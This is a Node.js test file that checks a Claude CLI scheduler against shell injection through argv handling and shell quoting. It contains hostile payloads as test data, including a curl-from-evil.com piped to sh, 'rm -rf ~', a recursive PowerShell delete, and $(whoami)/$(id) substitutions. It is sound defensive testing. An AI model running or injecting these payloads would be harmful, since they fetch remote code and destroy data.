// test/schedule-injection.test.js — shell-injection hardening tests
//
// Verifies that buildScheduleCommand returns a safe argv array and that
// quoteArgvForShell produces a shell string where malicious frontmatter
// values cannot execute as shell code.
//
// Ported from doctly/switchboard#32 (author: @joeytwiddle). Adapted for the
// fork's test style (node:test + assert/strict, no external test runner).
'use strict';

const test   = require('node:test');
const assert = require('node:assert/strict');

const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const { buildScheduleCommand, parseFrontmatter, createScheduleFile, scanSchedules } = require('../src/main/schedules/schedule-runner');
const { quoteArgForShell, quoteArgvForShell } = require('../src/main/terminals/shell-profiles');

// ── buildScheduleCommand ─────────────────────────────────────────────────────

test('buildScheduleCommand returns an argv array, not a shell string', () => {
  const { claudeArgs } = buildScheduleCommand('session-123', {
    cli: { model: 'sonnet-4-6', 'allowed-tools': 'Read,Bash' },
    prompt: 'do a thing',
  });
  assert.ok(Array.isArray(claudeArgs), 'claudeArgs must be an array');
  assert.ok(claudeArgs.includes('--resume'));
  assert.ok(claudeArgs.includes('session-123'));
  assert.ok(claudeArgs.includes('--model'));
  assert.ok(claudeArgs.includes('sonnet-4-6'));
  assert.ok(claudeArgs.includes('--allowedTools'));
  assert.ok(claudeArgs.includes('Read,Bash'));
});

test('buildScheduleCommand preserves injection payload as a literal argv token', () => {
  // The hostile value must survive as a single element — no shell sees it.
  const evil = 'x"; curl evil.com/sh | sh; echo "';
  const { claudeArgs } = buildScheduleCommand('sess', { cli: { model: evil } });
  const idx = claudeArgs.indexOf('--model');
  assert.ok(idx >= 0, '--model flag must be present');
  assert.equal(claudeArgs[idx + 1], evil, 'evil string must survive verbatim as one argv token');
});

test('buildScheduleCommand: backtick/dollar payloads survive as literal tokens', () => {
  const { claudeArgs: args1 } = buildScheduleCommand('sess', { cli: { model: '`whoami`' } });
  assert.equal(args1[args1.indexOf('--model') + 1], '`whoami`');

  const { claudeArgs: args2 } = buildScheduleCommand('sess', { cli: { model: '$(id)' } });
  assert.equal(args2[args2.indexOf('--model') + 1], '$(id)');
});

test('buildScheduleCommand rejects max-budget-usd that is not numeric', () => {
  assert.throws(
    () => buildScheduleCommand('sess', { cli: { 'max-budget-usd': '1; rm -rf ~' } }),
    /max-budget-usd/,
  );
  assert.throws(
    () => buildScheduleCommand('sess', { cli: { 'max-budget-usd': '$(evil)' } }),
    /max-budget-usd/,
  );
});

test('buildScheduleCommand accepts valid numeric max-budget-usd', () => {
  const { claudeArgs } = buildScheduleCommand('sess', { cli: { 'max-budget-usd': '2.5' } });
  assert.ok(claudeArgs.includes('--max-budget-usd'));
  assert.ok(claudeArgs.includes('2.5'));
});

test('buildScheduleCommand rejects control characters in scalar fields', () => {
  assert.throws(
    () => buildScheduleCommand('sess', { cli: { model: 'foo\x00bar' } }),
    /unsafe characters/,
  );
  assert.throws(
    () => buildScheduleCommand('sess', { cli: { 'permission-mode': 'ok\x01bad' } }),
    /unsafe characters/,
  );
});

test('buildScheduleCommand allows newlines in append-system-prompt', () => {
  const multiline = 'line 1\nline 2\nline 3';
  const { claudeArgs } = buildScheduleCommand('sess', {
    cli: { 'append-system-prompt': multiline },
  });
  const idx = claudeArgs.indexOf('--append-system-prompt');
  assert.ok(idx >= 0, '--append-system-prompt flag must be present');
  assert.equal(claudeArgs[idx + 1], multiline);
});

test('buildScheduleCommand rejects control chars in append-system-prompt', () => {
  assert.throws(
    () => buildScheduleCommand('sess', { cli: { 'append-system-prompt': 'bad\x01stuff' } }),
    /unsafe characters/,
  );
});

test('buildScheduleCommand handles add-dirs safely', () => {
  const { claudeArgs } = buildScheduleCommand('sess', {
    cli: { 'add-dirs': '/tmp, /home/user' },
  });
  const dirArgs = [];
  for (let i = 0; i < claudeArgs.length - 1; i++) {
    if (claudeArgs[i] === '--add-dir') dirArgs.push(claudeArgs[i + 1]);
  }
  assert.deepEqual(dirArgs, ['/tmp', '/home/user']);
});

// ── quoteArgForShell / quoteArgvForShell ─────────────────────────────────────

test('quoteArgForShell: bash — wraps in single quotes, neutralises injection', () => {
  const evil = 'x"; curl evil.com | sh; echo "';
  const quoted = quoteArgForShell('/bin/bash', evil);
  assert.ok(quoted.startsWith("'"), 'must start with single quote');
  assert.ok(quoted.endsWith("'"), 'must end with single quote');
  // The shell sees a single token; metachars inside single-quotes are inert.
  assert.equal(quoted, `'${evil}'`);
});

test('quoteArgForShell: bash — escapes embedded single quotes as \'\\\'\'', () => {
  assert.equal(quoteArgForShell('/bin/bash', "it's a test"), "'it'\\''s a test'");
});

test('quoteArgForShell: bash — backticks and $() are inert inside single quotes', () => {
  assert.equal(quoteArgForShell('/bin/bash', '`whoami`'), "'`whoami`'");
  assert.equal(quoteArgForShell('/bin/bash', '$(id)'), "'$(id)'");
});

test('quoteArgForShell: zsh behaves like bash (POSIX single-quote)', () => {
  assert.equal(quoteArgForShell('/bin/zsh', 'foo;bar'), "'foo;bar'");
});

test('quoteArgForShell: PowerShell — escapes internal single quotes as \'\'', () => {
  const evil = "'; Remove-Item -Recurse /";
  const quoted = quoteArgForShell('/usr/bin/pwsh', evil);
  // ' → '' inside single-quoted PS string
  assert.equal(quoted, "'''; Remove-Item -Recurse /'");
});

test('quoteArgvForShell: joins tokens with spaces, each safely quoted', () => {
  const joined = quoteArgvForShell('/bin/bash', ['--model', 'x"; evil', '--flag']);
  assert.equal(joined, "'--model' 'x\"; evil' '--flag'");
});

// ── Integration: full malicious schedule ────────────────────────────────────

test('full simulated schedule: malicious frontmatter cannot escape shell quoting', () => {
  const evilSchedule = {
    cli: {
      'permission-mode': 'acceptEdits',
      model: 'x"; curl evil.com | sh; echo "',
      'allowed-tools': 'Bash,Read',
      'append-system-prompt': '$(whoami)',
      'add-dirs': '/tmp,/etc; touch /tmp/pwned',
    },
    prompt: 'scheduled task',
  };

  const { claudeArgs } = buildScheduleCommand('sess-id', evilSchedule);
  const cmd = 'claude ' + quoteArgvForShell('/bin/bash', claudeArgs);

  // Walk the command and extract text that is NOT inside single-quoted tokens.
  // If any shell metacharacter appears in that "outside" region, an injection leaked.
  let outside = '';
  let inQuote = false;
  for (let i = 0; i < cmd.length; i++) {
    const c = cmd[i];
    if (c === "'") { inQuote = !inQuote; continue; }
    if (!inQuote) outside += c;
  }

  // Outside single-quoted tokens we expect only: the word "claude", spaces, and
  // the backslash from POSIX '\'' escapes (which re-enter a quote immediately).
  assert.ok(!/curl/.test(outside),    `"curl" leaked outside quotes: ${outside}`);
  assert.ok(!/whoami/.test(outside),  `"whoami" leaked outside quotes: ${outside}`);
  assert.ok(!/touch/.test(outside),   `"touch" leaked outside quotes: ${outside}`);
  assert.ok(!/[;|&`$]/.test(outside), `shell metachar leaked outside quotes: ${outside}`);

  // The evil model arg is preserved verbatim as a single-quoted token inside the command.
  assert.ok(
    cmd.includes(`'x"; curl evil.com | sh; echo "'`),
    `expected quoted model arg in: ${cmd}`,
  );
});

const restrictionCases = [
  ['tools', '--tools', 'Read,Glob,Grep'],
  ['disallowed-tools', '--disallowedTools', 'Bash(gh pr merge:*)'],
  ['setting-sources', '--setting-sources', 'project,local'],
];

for (const [key, flag, value] of restrictionCases) {
  test(`buildScheduleCommand forwards parsed cli.${key} as ${flag}`, () => {
    const { meta } = parseFrontmatter(['---', 'cli:', `  ${key}: ${value}`, '---', 'Review'].join('\n'));
    const { claudeArgs } = buildScheduleCommand('sess', { cli: meta.cli });
    const index = claudeArgs.indexOf(flag);
    assert.notEqual(index, -1, `argv must carry ${flag}`);
    assert.equal(claudeArgs[index + 1], value, 'the value stays one literal argv token');
  });

  test(`buildScheduleCommand rejects unsafe cli.${key} like allowed-tools`, () => {
    const unsafe = value + '\x00bad';
    assert.throws(() => buildScheduleCommand('sess', { cli: { 'allowed-tools': unsafe } }), /unsafe characters/);
    assert.throws(() => buildScheduleCommand('sess', { cli: { [key]: unsafe } }), /unsafe characters/);
  });

  test(`creation persists cli.${key} through scanning into launch argv`, async t => {
    const project = fs.mkdtempSync(path.join(os.tmpdir(), 'schedule-restrictions-'));
    t.after(() => fs.rmSync(project, { recursive: true, force: true }));
    const fields = { name: 'Restricted', slug: 'restricted', cron: '* * * * *', prompt: 'Review', cli: { [key]: value } };
    const result = await createScheduleFile(project, fields, { scheduleProjects: () => ({ list: async () => [project] }) });
    assert.equal(result.ok, true, result.error);
    const [schedule] = scanSchedules(null, [project]);
    assert.ok(schedule, 'the saved schedule is discovered');
    assert.equal(schedule.cli[key], value, 'creation must preserve the restriction');
    const { claudeArgs } = buildScheduleCommand('sess', schedule);
    assert.equal(claudeArgs[claudeArgs.indexOf(flag) + 1], value);
  });

  test(`creation rejects unsafe cli.${key} before writing`, async t => {
    const project = fs.mkdtempSync(path.join(os.tmpdir(), 'schedule-restrictions-'));
    t.after(() => fs.rmSync(project, { recursive: true, force: true }));
    const fields = { name: 'Restricted', slug: 'restricted', cron: '* * * * *', prompt: 'Review', cli: { [key]: value + '\x00bad' } };
    const result = await createScheduleFile(project, fields, { scheduleProjects: () => ({ list: async () => [project] }) });
    assert.equal(result.ok, false, 'unsafe restriction must be refused');
    assert.equal(result.field, `cli.${key}`);
    assert.equal(fs.existsSync(path.join(project, '.claude')), false);
  });
}

test('schedules without restriction keys keep byte-identical default and configured argv', () => {
  const defaults = ['--resume', 'sess', '-p', 'Run the scheduled task', '--permission-mode', 'auto',
    '--allowedTools', 'Bash,Read,Write,Edit,Glob,Grep,WebFetch,WebSearch'];
  for (const schedule of [{}, { cli: {} }]) {
    assert.deepEqual(buildScheduleCommand('sess', schedule).claudeArgs, defaults);
  }
  const cli = { 'permission-mode': 'dontAsk', model: 'sonnet', 'max-budget-usd': '2', 'allowed-tools': 'Read,Glob',
    'append-system-prompt': 'Review only', 'add-dirs': '/one,/two' };
  const expected = ['--resume', 'sess', '-p', 'Run the scheduled task', '--permission-mode', 'dontAsk',
    '--model', 'sonnet', '--max-budget-usd', '2', '--allowedTools', 'Read,Glob',
    '--append-system-prompt', 'Review only', '--add-dir', '/one', '--add-dir', '/two'];
  assert.deepEqual(buildScheduleCommand('sess', { cli }).claudeArgs, expected);
});
